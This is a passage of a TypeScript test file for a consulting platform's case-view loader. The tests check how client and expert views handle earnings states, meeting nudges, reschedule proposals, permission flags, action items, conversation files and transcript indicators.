   * membership (ADR-1029) and survive individual departures; there is no `created_by_user_id`
   * on an engagement to name a single client person from anyway.
   */
  it('EXPERT lens never links the client COMPANY in the header', async () => {
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();
    expect(view.header.counterpartyOrgLabel).toBe('Northwind Industrial');
    expect(view.header.counterpartyOrgHref).toBeNull();
  });

  it('EXPERT lens names the client COMPANY, with no forward CTA', async () => {
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();
    expect(view.party).toEqual({
      name: 'Northwind Industrial',
      headline: null,
      orgLabel: null,
      avatarUrl: null,
      initials: 'NI',
      profileHref: null,
      availableForWork: true,
      // ⚠⚠ NOTHING EVALUATIVE ON THE EXPERT LENS (BAL-422). FAT_PROFILE carries 4.3/2 and
      // NEITHER value survives this branch — the expert is not scoring the client, and the
      // delivering expert's own rating must not ride along onto the company card either.
      ratingAverage: null,
      ratingCount: 0,
    });
  });

  it('degrades a missing company to a neutral label rather than failing the load', async () => {
    seed({ access: { lens: 'expert' } });
    m.findCompany.mockResolvedValue(undefined);
    const view = await loadOrThrow();
    expect(view.party.name).toBe('the client');
  });

  it('degrades a missing expert user to a neutral person label', async () => {
    m.findUser.mockImplementation((id: string) =>
      Promise.resolve(
        id === USER_ID ? { firstName: 'Dana', lastName: 'Whitfield', avatarUrl: null } : undefined
      )
    );
    const view = await loadOrThrow();
    expect(view.party.name).toBe('An expert');
    expect(view.party.initials).toBe('AE');
  });

  it('names the agency the case is PINNED to, not the one the profile links now', async () => {
    m.findProfile.mockResolvedValue({ ...FAT_PROFILE, agencyId: 'agency-new', type: 'agency' });
    m.findCase.mockResolvedValue({ ...OPEN_CASE, deliveringAgencyId: 'agency-pinned' });
    m.findAgency.mockResolvedValue({ id: 'agency-pinned', name: 'Pinned Partners' });

    const view = await loadOrThrow();

    expect(m.findAgency).toHaveBeenCalledWith('agency-pinned');
    expect(m.findAgency).not.toHaveBeenCalledWith('agency-new');
    expect(view.party.orgLabel).toBe('Pinned Partners');
  });

  it('resolves no agency at all for an INDEPENDENT expert', async () => {
    await loadOrThrow();
    expect(m.findAgency).not.toHaveBeenCalled();
  });

  it('hands the people groups through from loadCasePeople and passes it the case inputs', async () => {
    const view = await loadOrThrow();
    expect(view.peopleGroups).toBe(PEOPLE_GROUPS);
    expect(mockLoadCasePeople).toHaveBeenCalledTimes(1);
    expect(mockLoadCasePeople).toHaveBeenCalledWith({
      lens: 'client',
      viewerUserId: USER_ID,
      deliveringExpertUserId: EXPERT_USER_ID,
      deliveringAgencyId: null,
      clientPartyLabel: 'Northwind Industrial',
      expertPartyLabel: 'Amara Okafor',
      meetingIds: ['m1'],
      upcomingMeetingIds: [],
    });
  });
});

describe('loadCase — the earnings aggregate stays a DISCRIMINATED state, never a flat zero', () => {
  // ⚠ F9 (BAL-466 fix round) — RENAMED: `openSession` DOES write `engagement_id` now, for every
  // presence session BAL-466's admission seam opens (see `sumEarnings.mockResolvedValue`d
  // `pending`/`finalized` fixtures below). This fixture's default mock (no admitted client on
  // this case) is what makes `not_yet` the answer here, not an absence of any writer.
  it('keeps not_yet distinct from a real zero — the default fixture has no admitted client', async () => {
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();
    expect(view).toMatchObject({
      earnings: { state: 'not_yet', earningsAudMinor: null, finalizedCount: 0, pendingCount: 0 },
    });
  });

  it('reports pending WITHOUT a figure — a money claim needs a finalized session', async () => {
    seed({ access: { lens: 'expert' } });
    m.sumEarnings.mockResolvedValue({
      state: 'pending',
      finalizedSessionCount: 0,
      pendingSessionCount: 3,
      earningsAudMinor: null,
    });
    const view = await loadOrThrow();
    expect(view).toMatchObject({
      earnings: { state: 'pending', earningsAudMinor: null, pendingCount: 3 },
    });
  });

  it('passes a FINALIZED figure through, including a legitimate zero', async () => {
    seed({ access: { lens: 'expert' } });
    m.sumEarnings.mockResolvedValue({
      state: 'finalized',
      finalizedSessionCount: 2,
      pendingSessionCount: 1,
      earningsAudMinor: 0,
    });
    const view = await loadOrThrow();
    expect(view).toMatchObject({
      earnings: {
        state: 'finalized',
        earningsAudMinor: 0,
        finalizedCount: 2,
        pendingCount: 1,
      },
    });
  });

  it('degrades a null aggregate to the EMPTY state, never a fabricated zero figure', async () => {
    seed({ access: { lens: 'expert' } });
    m.sumEarnings.mockResolvedValue(null);
    const view = await loadOrThrow();
    expect(view).toMatchObject({ earnings: { state: 'not_yet', earningsAudMinor: null } });
  });
});

describe('loadCase — the nudge', () => {
  it('names the SOONEST still-expected consultation, breaking ties on id', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m-late', {
        status: 'scheduled',
        outcome: null,
        startedAt: null,
        scheduledStart: new Date('2026-09-01T10:00:00Z'),
      }),
      meeting('m-soon', {
        status: 'scheduled',
        outcome: null,
        startedAt: null,
        scheduledStart: new Date('2026-08-20T10:00:00Z'),
      }),
    ]);
    const view = await loadOrThrow();
    expect(view.nudge).toMatchObject({
      kind: 'upcoming',
      meetingId: 'm-soon',
      serverNowIso: NOW.toISOString(),
    });
  });

  /** ⚠ `in_progress` COUNTS: a call happening RIGHT NOW is the most urgent thing the header
   *  can say. Excluding it would show "Nothing booked yet" to two people mid-consultation. */
  it('treats an IN-PROGRESS call as the upcoming consultation, and marks it live', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m-live', {
        status: 'in_progress',
        outcome: null,
        scheduledStart: new Date('2026-08-12T11:50:00Z'),
        startedAt: new Date('2026-08-12T11:51:00Z'),
      }),
    ]);
    const view = await loadOrThrow();
    expect(view.nudge).toMatchObject({ kind: 'upcoming', meetingId: 'm-live', live: true });
  });

  it('emits an ISO string, never a Date — the view must be serialisable', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1', {
        status: 'scheduled',
        outcome: null,
        startedAt: null,
        scheduledStart: new Date('2026-08-20T10:00:00Z'),
      }),
    ]);
    const view = await loadOrThrow();
    if (view.nudge === null || view.nudge.kind !== 'upcoming') {
      throw new Error('expected an upcoming nudge');
    }
    expect(view.nudge.scheduledStartIso).toBe('2026-08-20T10:00:00.000Z');
    expect(view.nudge.serverNowIso).toBe(NOW.toISOString());
  });

  it('nudges nothing-booked when every consultation is already behind us', async () => {
    const view = await loadOrThrow();
    expect(view.nudge).toEqual({ kind: 'nothing_booked' });
  });
});

/**
 * BAL-581 — `nudge.roomReady`, resolved via `isVenueReadyById` against the SAME full rows this
 * loader already read for the `'upcoming'` arm. Fail-closed by construction: `isVenueReadyById`
 * returns `false` for a meeting id it cannot find in `meetings`.
 */
describe("loadCase — the nudge's roomReady (BAL-581)", () => {
  const SCHEDULED_START = new Date('2026-08-20T10:00:00Z');

  it('is TRUE when the upcoming meeting is stamped with the derived room name', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1', {
        status: 'scheduled',
        outcome: null,
        startedAt: null,
        scheduledStart: SCHEDULED_START,
      }),
    ]);
    const view = await loadOrThrow();
    expect(view.nudge).toMatchObject({ kind: 'upcoming', roomReady: true });
  });

  it('is FALSE when the upcoming meeting has no venue at all', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1', {
        status: 'scheduled',
        outcome: null,
        startedAt: null,
        scheduledStart: SCHEDULED_START,
        dailyRoomName: null,
        joinUrl: null,
      }),
    ]);
    const view = await loadOrThrow();
    expect(view.nudge).toMatchObject({ kind: 'upcoming', roomReady: false });
  });

  it('is FALSE when the stamped room name does not match the derived one', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1', {
        status: 'scheduled',
        outcome: null,
        startedAt: null,
        scheduledStart: SCHEDULED_START,
        dailyRoomName: 'balo-mismatched00000000000000000',
        joinUrl: 'https://balo.daily.co/balo-mismatched00000000000000000',
      }),
    ]);
    const view = await loadOrThrow();
    expect(view.nudge).toMatchObject({ kind: 'upcoming', roomReady: false });
  });
});

/**
 * BAL-411 — the reschedule-proposal read, and the two new nudge arms it feeds. `selectCaseNudge`
 * and `deriveCaseConsultationState` are the REAL pure functions (only `@balo/db` is mocked), so
 * these tests pin the LOADER's wiring — that it reads `findLivePendingByMeetingIds`, derives
 * liveness itself via `rescheduleProposalIsLive`, and threads the SAME set into both the nudge
 * and the consultation row so the two can never disagree.
 */
describe('loadCase — the reschedule-proposal read (BAL-411)', () => {
  const SCHEDULED_START = new Date('2026-08-20T10:00:00Z');

  function scheduledMeeting(id = 'm1'): Record<string, unknown> {
    return meeting(id, {
      status: 'scheduled',
      outcome: null,
      startedAt: null,
      scheduledStart: SCHEDULED_START,
    });
  }

  function liveProposal(over: Record<string, unknown> = {}): Record<string, unknown> {
    return {
      proposalId: 'proposal-1',
      meetingId: 'm1',
      optionCount: 2,
      originalScheduledStart: SCHEDULED_START,
      expiresAt: new Date('2026-08-20T09:00:00Z'), // ahead of NOW (2026-08-12)
      // BAL-567 — WHO proposed. Attribution only; nothing gates on it.
      proposedByUserId: EXPERT_USER_ID,
      ...over,
    };
  }

  it("reads proposals for the case's meeting ids", async () => {
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    await loadOrThrow();
    expect(m.findLiveProposals).toHaveBeenCalledWith(['m1']);
  });

  const PROPOSAL_DETAIL = {
    proposal: { id: 'proposal-1', createdAt: new Date('2026-08-13T09:00:00Z') },
    options: [
      { id: 'opt-1', scheduledStart: new Date('2026-08-21T10:00:00Z') },
      { id: 'opt-2', scheduledStart: new Date('2026-08-22T10:00:00Z') },
    ],
  };

  it('CLIENT lens — a live proposal on the next meeting suppresses "upcoming"', async () => {
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    m.findLiveProposals.mockResolvedValue([liveProposal()]);
    m.findProposalForAnswer.mockResolvedValue(PROPOSAL_DETAIL);

    const view = await loadOrThrow();

    expect(view.nudge).toEqual({
      kind: 'reschedule_proposal',
      proposalId: 'proposal-1',
      meetingId: 'm1',
      optionCount: 2,
      originalScheduledStartIso: SCHEDULED_START.toISOString(),
      expiresAtIso: '2026-08-20T09:00:00.000Z',
      // BAL-567 — `findNamesByIds` is seeded EMPTY in the default fixture, so the rule falls
      // back to the expert PARTY label rather than inventing a person. The dedicated
      // attribution describe below drives the readable-name arms.
      actorLabel: 'Amara Okafor',
    });
    expect(view.consultations[0]).toMatchObject({ state: 'pending_reschedule' });
  });

  it('EXPERT lens — the SAME live proposal renders reschedule_proposal_pending', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    m.findLiveProposals.mockResolvedValue([liveProposal()]);
    m.findProposalForAnswer.mockResolvedValue(PROPOSAL_DETAIL);

    const view = await loadOrThrow();

    expect(view.nudge).toEqual({
      kind: 'reschedule_proposal_pending',
      proposalId: 'proposal-1',
      meetingId: 'm1',
      optionCount: 2,
      expiresAtIso: '2026-08-20T09:00:00.000Z',
      actorLabel: 'Amara Okafor',
    });
  });

  it('an EXPIRED proposal (expiresAt <= now) is treated as absent — liveness derived HERE, not trusted from the row', async () => {
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    m.findLiveProposals.mockResolvedValue([
      liveProposal({ expiresAt: new Date('2026-08-01T00:00:00Z') }), // before NOW
    ]);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ kind: 'upcoming', meetingId: 'm1' });
    expect(view.consultations[0]).toMatchObject({ state: 'scheduled' });
  });

  // Item 12 — a race between the PROJECTION read (`findLiveProposals`) and the DETAIL read
  // (`findPendingForAnswer`): the proposal resolved (answered/withdrawn) in between. The nudge
  // must fall all the way back to `upcoming`, never render a `reschedule_proposal` nudge with
  // zero options and a fabricated `proposedAtIso` (the deadline, previously).
  it('CLIENT lens — the detail read finding nothing falls the WHOLE nudge back to upcoming', async () => {
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    m.findLiveProposals.mockResolvedValue([liveProposal()]);
    m.findProposalForAnswer.mockResolvedValue(undefined);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ kind: 'upcoming', meetingId: 'm1' });
  });

  it('a proposal on a DIFFERENT meeting than nextScheduled does not compete for the header', async () => {
    m.listMeetings.mockResolvedValue([scheduledMeeting('m1')]);
    m.findLiveProposals.mockResolvedValue([liveProposal({ meetingId: 'm-other' })]);

    const view = await loadOrThrow();

    expect(view.nudge).toMatchObject({ kind: 'upcoming', meetingId: 'm1' });
  });
});

describe('loadCase — canProposeReschedule axis resolution (BAL-411)', () => {
  const SCHEDULED_START = new Date('2026-08-20T10:00:00Z');

  function scheduledMeeting(id = 'm1'): Record<string, unknown> {
    return meeting(id, {
      status: 'scheduled',
      outcome: null,
      startedAt: null,
      scheduledStart: SCHEDULED_START,
    });
  }

  it('is TRUE for the expert on an open case with an upcoming meeting and no live proposal', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);

    const view = await loadOrThrow();
    expect(view.consultations[0]).toMatchObject({ canProposeReschedule: true });
  });

  it('is FALSE when a live proposal is already outstanding on the next meeting', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    m.findLiveProposals.mockResolvedValue([
      {
        proposalId: 'proposal-1',
        meetingId: 'm1',
        optionCount: 1,
        originalScheduledStart: SCHEDULED_START,
        expiresAt: new Date('2026-08-20T09:00:00Z'),
      },
    ]);

    const view = await loadOrThrow();
    expect(view.consultations[0]).toMatchObject({ canProposeReschedule: false });
  });

  it('is FALSE when nothing is booked — there is no UPCOMING meeting to propose a move on', async () => {
    // `seed()`'s default meeting is `status: 'ended'` — a row still exists (past consultation
    // history), it is simply not movable.
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();
    expect(view.consultations[0]).toMatchObject({ canProposeReschedule: false });
    expect(view.nudge).toEqual({ kind: 'nothing_booked' });
  });

  it('is FALSE on a CLOSED case, without resolving any capability for it', async () => {
    seed({
      access: { lens: 'expert' },
      caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
    });
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);

    const view = await loadOrThrow();
    expect(view.consultations[0]).toMatchObject({ canProposeReschedule: false });
  });

  it('is FALSE when the engagement axis says no', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    mockHasEngagementCapability.mockResolvedValue(false);

    const view = await loadOrThrow();
    expect(view.consultations[0]).toMatchObject({ canProposeReschedule: false });
  });
});

// Item 18 (security LOW) — `canManageReschedule` is the WITHDRAW holder set, deliberately
// separate from the per-row `canProposeReschedule`: it must stay TRUE precisely when a live
// proposal exists (the one case that row flag is always FALSE), so it needs its OWN coverage
// rather than inheriting the sibling's.
describe('loadCase — canManageReschedule (fix round 1 item 18)', () => {
  const SCHEDULED_START = new Date('2026-08-20T10:00:00Z');

  function scheduledMeeting(id = 'm1'): Record<string, unknown> {
    return meeting(id, {
      status: 'scheduled',
      outcome: null,
      startedAt: null,
      scheduledStart: SCHEDULED_START,
    });
  }

  it('is TRUE for the expert on an open case, WITH a live proposal outstanding (unlike canProposeReschedule)', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    m.findLiveProposals.mockResolvedValue([
      {
        proposalId: 'proposal-1',
        meetingId: 'm1',
        optionCount: 1,
        originalScheduledStart: SCHEDULED_START,
        expiresAt: new Date('2026-08-20T09:00:00Z'),
      },
    ]);
    m.findProposalForAnswer.mockResolvedValue({
      proposal: { id: 'proposal-1', createdAt: new Date('2026-08-13T09:00:00Z') },
      options: [{ id: 'opt-1', scheduledStart: new Date('2026-08-21T10:00:00Z') }],
    });

    const view = await loadOrThrow();
    expect(view.consultations[0]).toMatchObject({ canProposeReschedule: false });
    expect(view).toMatchObject({ canManageReschedule: true });
  });

  it('is FALSE on a CLOSED case, without resolving any capability for it', async () => {
    seed({
      access: { lens: 'expert' },
      caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
    });
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    mockHasEngagementCapability.mockClear();

    const view = await loadOrThrow();
    expect(view).toMatchObject({ canManageReschedule: false });
    expect(mockHasEngagementCapability).not.toHaveBeenCalled();
  });

  it('is FALSE when the engagement axis says no', async () => {
    seed({ access: { lens: 'expert' } });
    m.listMeetings.mockResolvedValue([scheduledMeeting()]);
    mockHasEngagementCapability.mockResolvedValue(false);

    const view = await loadOrThrow();
    expect(view).toMatchObject({ canManageReschedule: false });
  });
});

describe('loadCase — action items are bucketed relative to the LENS', () => {
  function item(
    id: string,
    assigneeParty: string | null,
    status = 'open'
  ): Record<string, unknown> {
    return {
      id,
      body: 'Send the sandbox credentials',
      status,
      assigneeParty,
      dueAt: null,
      meetingId: null,
    };
  }

  it('splits yours / theirs / unassigned from the CLIENT seat', async () => {
    m.listActionItems.mockResolvedValue([
      item('a-client', 'client'),
      item('a-expert', 'expert'),
      item('a-none', null),
    ]);
    const view = await loadOrThrow();
    expect(view.actionItems.yours.map((node) => node.id)).toEqual(['a-client']);
    expect(view.actionItems.theirs.map((node) => node.id)).toEqual(['a-expert']);
    expect(view.actionItems.unassigned.map((node) => node.id)).toEqual(['a-none']);
  });

  it('MIRRORS the split from the EXPERT seat — same rows, opposite buckets', async () => {
    seed({ access: { lens: 'expert' } });
    m.listActionItems.mockResolvedValue([item('a-client', 'client'), item('a-expert', 'expert')]);
    const view = await loadOrThrow();
    expect(view.actionItems.yours.map((node) => node.id)).toEqual(['a-expert']);
    expect(view.actionItems.theirs.map((node) => node.id)).toEqual(['a-client']);
  });

  it('counts the total across every bucket', async () => {
    m.listActionItems.mockResolvedValue([
      item('a1', 'client', 'done'),
      item('a2', 'expert', 'done'),
      item('a3', null),
    ]);
    const view = await loadOrThrow();
    expect(view.actionItems).toMatchObject({ totalCount: 3 });
  });

  it('makes the done toggle live on an OPEN case when the viewer holds the act right', async () => {
    m.listActionItems.mockResolvedValue([item('a1', 'client')]);
    const view = await loadOrThrow();
    expect(view.actionItems.canToggle).toBe(true);
    expect(mockMayToggle).toHaveBeenCalledWith(
      { id: USER_ID },
      { lens: 'client', engagementId: ENGAGEMENT_ID, companyId: COMPANY_ID }
    );
  });

  it('honours a false act-right answer', async () => {
    m.listActionItems.mockResolvedValue([item('a1', 'client')]);
    mockMayToggle.mockResolvedValue(false);
    expect((await loadOrThrow()).actionItems.canToggle).toBe(false);
  });

  it('a CLOSED case is never toggleable and resolves no act-right read', async () => {
    seed({ caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' } });
    m.listActionItems.mockResolvedValue([item('a1', 'client')]);
    expect((await loadOrThrow()).actionItems.canToggle).toBe(false);
    expect(mockMayToggle).not.toHaveBeenCalled();
  });

  it('an item-less case resolves no act-right read', async () => {
    m.listActionItems.mockResolvedValue([]);
    expect((await loadOrThrow()).actionItems.canToggle).toBe(false);
    expect(mockMayToggle).not.toHaveBeenCalled();
  });

  it('addresses the counterparty by FIRST name on the client lens', async () => {
    const view = await loadOrThrow();
    expect(view.actionItems.counterpartyLabel).toBe('Amara');
  });

  it('addresses the client COMPANY on the expert lens', async () => {
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();
    expect(view.actionItems.counterpartyLabel).toBe('Northwind Industrial');
  });
});

describe('loadCase — the conversation region', () => {
  it('carries the gate-composed writability, so composer and server cannot disagree', async () => {
    seed({ access: { conversationWritable: false } });
    const view = await loadOrThrow();
    expect(view.conversation.writable).toBe(false);
    // ...while staying fully READABLE.
    expect(view.conversation.conversationId).toBe(CONVERSATION_ID);
  });

  it('maps the first page and reports whether more exists', async () => {
    m.listMessagesPage.mockResolvedValue({
      messages: [
        {
          id: 'msg-1',
          conversationId: CONVERSATION_ID,
          body: '<p>Here is the flow.</p>',
          senderUserId: EXPERT_USER_ID,
          senderFirstName: 'Amara',
          senderLastName: 'Okafor',
          createdAt: new Date('2026-07-02T10:00:00Z'),
        },
      ],
      hasEarlier: true,
    });
    const view = await loadOrThrow();
    expect(view.conversation.initialHasEarlier).toBe(true);
    expect(view.conversation.initialMessages).toEqual([
      {
        id: 'msg-1',
        conversationId: CONVERSATION_ID,
        bodyHtml: '<p>Here is the flow.</p>',
        senderUserId: EXPERT_USER_ID,
        senderName: 'Amara Okafor',
        createdAtIso: '2026-07-02T10:00:00.000Z',
      },
    ]);
  });

  /** The repository returns oldest-first; the files panel reads newest-first. */
  it('REVERSES conversation files to newest-first and attributes uploaders in ONE query', async () => {
    m.listConversationFiles.mockResolvedValue([
      convFile('cf-old', EXPERT_USER_ID, '2026-07-01T10:00:00Z'),
      convFile('cf-mid', EXPERT_USER_ID, '2026-07-02T10:00:00Z'),
      convFile('cf-new', USER_ID, '2026-07-03T10:00:00Z'),
    ]);
    m.findNames.mockResolvedValue([
      { id: EXPERT_USER_ID, firstName: 'Amara', lastName: 'Okafor' },
      { id: USER_ID, firstName: 'Dana', lastName: 'Whitfield' },
    ]);

    const view = await loadOrThrow();

    expect(view.conversation.initialFiles.map((file) => file.id)).toEqual([
      'cf-new',
      'cf-mid',
      'cf-old',
    ]);
    // ONE batched query over the DISTINCT uploader set — never one per file.
    const conversationLookups = m.findNames.mock.calls.filter((call) => {
      const [ids] = call as [string[]];
      return ids.includes(EXPERT_USER_ID) && ids.includes(USER_ID);
    });
    expect(conversationLookups).toHaveLength(1);
  });

  it('skips the uploader lookup entirely when the thread has no files', async () => {
    await loadOrThrow();
    expect(m.findNames).not.toHaveBeenCalled();
  });

  it('reports realtime as configured or not, straight from the probe', async () => {
    mockIsRealtimeConfigured.mockReturnValue(false);
    const view = await loadOrThrow();
    expect(view.conversation.realtimeEnabled).toBe(false);
  });
});

function convFile(id: string, uploadedByUserId: string, iso: string): Record<string, unknown> {
  return {
    id,
    conversationId: CONVERSATION_ID,
    fileName: id + '.pdf',
    contentType: 'application/pdf',
    sizeBytes: 2048,
    r2Key: 'conversation-files/secret/' + id,
    uploadedByUserId,
    createdAt: new Date(iso),
  };
}

/**
 * BAL-651 — a Call now meeting still ringing is left out of the consultation ROWS only. The nudge
 * keeps it, so the callee's Join works; a finished Call now row carries its note.
 */
describe('loadCase — Call now rows (BAL-651)', () => {
  const ringing = (meetingId: string): Record<string, unknown> => ({
    meetingId,
    placement: 'new_meeting',
    status: 'ringing',
    createdAt: new Date('2026-08-12T11:59:00Z'),
    expiresAt: new Date('2026-08-12T12:01:00Z'),
    endedAt: null,
  });
  const connected = (meetingId: string, placement: string): Record<string, unknown> => ({
    meetingId,
    placement,
    status: 'connected',
    createdAt: new Date('2026-08-12T11:00:00Z'),
    expiresAt: new Date('2026-08-12T11:02:00Z'),
    endedAt: new Date('2026-08-12T11:01:00Z'),
  });
  const upcomingCall = (id: string): Record<string, unknown> =>
    meeting(id, {
      status: 'scheduled',
      outcome: null,
      startedAt: null,
      scheduledStart: new Date('2026-08-12T12:00:00Z'),
      scheduledEnd: new Date('2026-08-12T12:15:00Z'),
    });

  it('reads both ring facts for the loaded meeting ids, once each', async () => {
    m.listMeetings.mockResolvedValue([meeting('m1'), meeting('m2')]);
    await loadOrThrow();
    expect(m.ringFactsForMeetings).toHaveBeenCalledTimes(1);
    expect(m.ringFactsForMeetings).toHaveBeenCalledWith(['m1', 'm2']);
    expect(m.inPlaceBookedStarts).toHaveBeenCalledWith(['m1', 'm2']);
  });

  it('leaves a RINGING call_now meeting out of the rows but keeps it for the nudge', async () => {
    m.listMeetings.mockResolvedValue([upcomingCall('m-ring')]);
    m.ringFactsForMeetings.mockResolvedValue([ringing('m-ring')]);

    const view = await loadOrThrow();

    expect(view.consultations).toEqual([]);
    expect(view.nudge).toMatchObject({ kind: 'upcoming', meetingId: 'm-ring' });
  });

  it('keeps a call_now meeting in the rows once its ring has connected, noted "unscheduled"', async () => {
    m.listMeetings.mockResolvedValue([upcomingCall('m-call')]);
    m.ringFactsForMeetings.mockResolvedValue([connected('m-call', 'new_meeting')]);

    const view = await loadOrThrow();

    expect(view.consultations.map((row) => row.meetingId)).toEqual(['m-call']);
    expect(view.consultations[0]?.callNowNote).toEqual({ kind: 'unscheduled' });
  });

  it("notes an in-place call as moved, from the audit row's booked start", async () => {
    m.listMeetings.mockResolvedValue([upcomingCall('m-moved')]);
    m.ringFactsForMeetings.mockResolvedValue([connected('m-moved', 'in_place')]);
    m.inPlaceBookedStarts.mockResolvedValue([
      { meetingId: 'm-moved', bookedStart: new Date('2026-08-12T15:00:00Z') },
    ]);

    const view = await loadOrThrow();

    expect(view.consultations[0]?.callNowNote).toEqual({
      kind: 'moved',
      bookedForIso: '2026-08-12T15:00:00.000Z',
    });
  });

  it('gives a booked consultation no note', async () => {
    const view = await loadOrThrow();
    expect(view.consultations[0]?.callNowNote).toBeNull();
  });
});

describe('loadCase — per-consultation counts and the transcript indicator', () => {
  it('gives a no_answer meeting NO row and no count (an unanswered Call now is not a consultation)', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1'),
      meeting('m-ring', { status: 'ended', outcome: 'no_answer' }),
    ]);

    const view = await loadOrThrow();

    expect(view.consultations.map((row) => row.meetingId)).toEqual(['m1']);
  });

  it('counts action items and meeting files against their own consultation', async () => {
    m.listMeetings.mockResolvedValue([meeting('m1'), meeting('m2')]);
    m.listActionItems.mockResolvedValue([
      { id: 'a1', body: 'x', status: 'open', assigneeParty: null, dueAt: null, meetingId: 'm1' },
      { id: 'a2', body: 'y', status: 'open', assigneeParty: null, dueAt: null, meetingId: 'm1' },
      { id: 'a3', body: 'z', status: 'open', assigneeParty: null, dueAt: null, meetingId: null },
    ]);
    m.listMeetingFiles.mockImplementation((meetingId: string) =>
      Promise.resolve(
        meetingId === 'm2'
          ? [
              {
                id: 'mf-1',
                meetingId: 'm2',
                party: 'expert',
                fileName: 'notes.pdf',
                contentType: 'application/pdf',
                sizeBytes: 10,
                r2Key: 'meeting-files/secret',
                uploadedByUserId: EXPERT_USER_ID,
                createdAt: new Date('2026-07-29T05:00:00Z'),
              },
            ]
          : []
      )
    );

    const view = await loadOrThrow();
    const byId = new Map(view.consultations.map((row) => [row.meetingId, row]));
    expect(byId.get('m1')?.actionItemCount).toBe(2);
    expect(byId.get('m2')?.actionItemCount).toBe(0);
    expect(byId.get('m2')?.fileCount).toBe(1);
    expect(byId.get('m1')?.fileCount).toBe(0);
  });

  it('marks ONLY the consultations whose transcript is READY', async () => {
    m.listMeetings.mockResolvedValue([meeting('m1'), meeting('m2')]);
    m.findTranscripts.mockResolvedValue(
      new Map([
        ['m1', { status: 'ready' }],
        ['m2', { status: 'processing' }],
      ])
    );
    const view = await loadOrThrow();
    const byId = new Map(view.consultations.map((row) => [row.meetingId, row]));
    expect(byId.get('m1')?.hasTranscript).toBe(true);
    expect(byId.get('m2')?.hasTranscript).toBe(false);
  });

  it('asks for transcripts ONCE for the whole case, restricted to ENDED consultations', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1'),
      meeting('m2', { status: 'scheduled', outcome: null, startedAt: null }),
    ]);
    await loadOrThrow();
    expect(m.findTranscripts).toHaveBeenCalledTimes(1);
    expect(m.findTranscripts).toHaveBeenCalledWith(['m1']);
  });

  it('skips the transcript read entirely when nothing has ended', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1', { status: 'scheduled', outcome: null, startedAt: null }),
    ]);
    const view = await loadOrThrow();
    expect(m.findTranscripts).not.toHaveBeenCalled();
    expect(view.consultations[0]?.hasTranscript).toBe(false);
  });

  /** ⚠ NEVER THROWS. A transcript indicator is decoration on a page whose job is to say what
   *  happened; a failed read degrades to "no indicator", never to a failed render. */
  it('degrades a FAILED transcript read to no indicator, and still renders the case', async () => {
    m.findTranscripts.mockRejectedValue(new Error('transcript store down'));
    const view = await loadOrThrow();
    expect(view.consultations[0]?.hasTranscript).toBe(false);
    expect(log.warn).toHaveBeenCalledWith(
      'Case surface transcript lookup failed',
      expect.objectContaining({ meetingCount: 1 })
    );
  });
});

/** `PresenceFacts` as `factsByMeetingIds` returns them — only `clientSideEverPresent` varies. */
function presenceFacts(clientSideEverPresent: boolean): Record<string, unknown> {
  return {
    expertEverPresent: false,
    expertOpen: false,
    clientSideEverPresent,
    anyOpen: false,
    lastLeftAt: clientSideEverPresent ? new Date('2026-07-29T04:20:00Z') : null,
    expertFirstJoinedAt: null,
  };
}

/** An `ended` + `missed_call` meeting: the expert never joined, so it never started. */
function missedCall(id: string): Record<string, unknown> {
  return meeting(id, { outcome: 'missed_call', startedAt: null });
}

/**
 * `missed_call` only says the delivering expert never joined. Whether anybody client-side did
 * is read from presence, and ONLY for those meetings; a known `false` renders `nobody_joined`.
 */
describe('loadCase — nobody_joined: the presence read behind a missed call', () => {
  it('makes NO presence query on a case with no missed call', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1'),
      meeting('m2', { outcome: 'no_show_client' }),
      meeting('m3', { outcome: null }),
      meeting('m4', { status: 'scheduled', outcome: null, startedAt: null }),
      meeting('m5', { status: 'cancelled', outcome: null, startedAt: null }),
    ]);
    const view = await loadOrThrow();
    expect(view.consultations).toHaveLength(5);
    expect(m.factsByMeetingIds).not.toHaveBeenCalled();
  });

  it('asks ONCE for the whole case, restricted to the missed-call consultations', async () => {
    m.listMeetings.mockResolvedValue([
      meeting('m1'),
      missedCall('m2'),
      meeting('m3', { outcome: 'no_show_client' }),
      missedCall('m4'),
      meeting('m5', { status: 'scheduled', outcome: null, startedAt: null }),
    ]);
    await loadOrThrow();
    expect(m.factsByMeetingIds).toHaveBeenCalledTimes(1);
    expect(m.factsByMeetingIds).toHaveBeenCalledWith(['m2', 'm4']);
  });

  it('renders nobody_joined ONLY where the client side is KNOWN to have been absent', async () => {
    m.listMeetings.mockResolvedValue([missedCall('m1'), missedCall('m2'), missedCall('m3')]);
